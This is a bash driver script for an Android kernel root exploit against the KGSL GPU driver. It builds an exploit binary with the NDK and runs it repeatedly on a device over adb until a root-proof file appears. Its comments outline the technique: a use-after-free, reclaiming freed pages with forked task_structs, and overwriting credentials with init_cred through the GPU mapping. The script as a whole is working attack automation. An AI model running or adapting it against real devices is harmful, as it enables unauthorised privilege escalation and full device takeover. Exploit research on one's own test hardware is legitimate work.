#!/usr/bin/env bash
# Fork-slab KGSL variant driver: trigger -> free -> fork children -> find a
# live child task_struct in the freed pages through the GPU mapping -> write
# init_cred through the GPU -> child reports root.
#
# Stop the other night driver first.  Binary name must start with kgsl-a64.
# Log: /tmp/kgsl_fork.log ; proof: /data/local/tmp/root_proof
set -u
cd "$(dirname "$0")/.." || exit 1
NDK_BIN=/home/dev/cdda-bb/tc/android-ndk-r19c/toolchains/llvm/prebuilt/linux-x86_64/bin
CC="$NDK_BIN/armv7a-linux-androideabi27-clang"
SRC_IN=exploits/gonvar/exploit/kgsl-forge.c
SRC_OUT=tools/kgsl-fork.c
BIN=/tmp/kgsl-a64-fork
CON=/tmp/fork.console
LOG=/tmp/kgsl_fork.log
N=${N:-40}

say() { printf '%s %s\n' "$(date '+%H:%M:%S')" "$*" | tee -a "$LOG"; }

[ -f "$SRC_IN" ] || { say "[-] missing $SRC_IN"; exit 1; }
say "[*] generating + building fork variant"
python3 -I tools/gen_fork.py "$SRC_IN" "$SRC_OUT" >>"$LOG" 2>&1 || { say "[-] generation failed"; exit 1; }
"$CC" -static -O2 -w -o "$BIN" "$SRC_OUT" >>"$LOG" 2>&1 || { say "[-] build failed"; exit 1; }

device_ready() {
    timeout 220 adb wait-for-device >/dev/null 2>&1 || return 1
    timeout 90 adb shell 'i=0; while [ "$(getprop sys.boot_completed)" != 1 ] && [ $i -lt 45 ]; do sleep 2; i=$((i+1)); done; getprop sys.boot_completed' 2>/dev/null | grep -q 1
}

for TRY in $(seq 1 "$N"); do
    if ! device_ready; then say "[-] device not ready (hang); stopping"; exit 2; fi
    say "[*] try $TRY"
    adb reboot >/dev/null 2>&1 || true
    if ! device_ready; then say "[-] device did not return; stopping"; exit 2; fi
    adb push "$BIN" /data/local/tmp/ >/dev/null 2>&1 || { sleep 3; continue; }
    timeout 20 adb shell 'rm -f /data/local/tmp/root_proof' >/dev/null 2>&1 || true

    : > "$CON"
    timeout 150 adb shell "chmod 755 /data/local/tmp/kgsl-a64-fork; env ALIAS=1 /data/local/tmp/kgsl-a64-fork" >"$CON" 2>&1

    { echo "=== try $TRY $(date)"; cat "$CON"; } >>"$LOG"

    if timeout 20 adb shell '[ -f /data/local/tmp/root_proof ] && cat /data/local/tmp/root_proof' 2>/dev/null | sed 's/^/[proof] /' | tee -a "$LOG" | grep -q .; then
        say "[+] ROOT on try $TRY"
        exit 0
    fi
    if grep -q "failed" "$CON"; then say "[-] build/run failed; stopping"; exit 1; fi
    LAST=$(grep -E '^\[Fp\]|^\[F\]' "$CON" 2>/dev/null | tail -1)
    say "[i] try $TRY result: ${LAST:-early death}"
    sleep 2
done

say "[*] fork variant finished (no ROOT). See /tmp/kgsl_fork.log."
exit 0
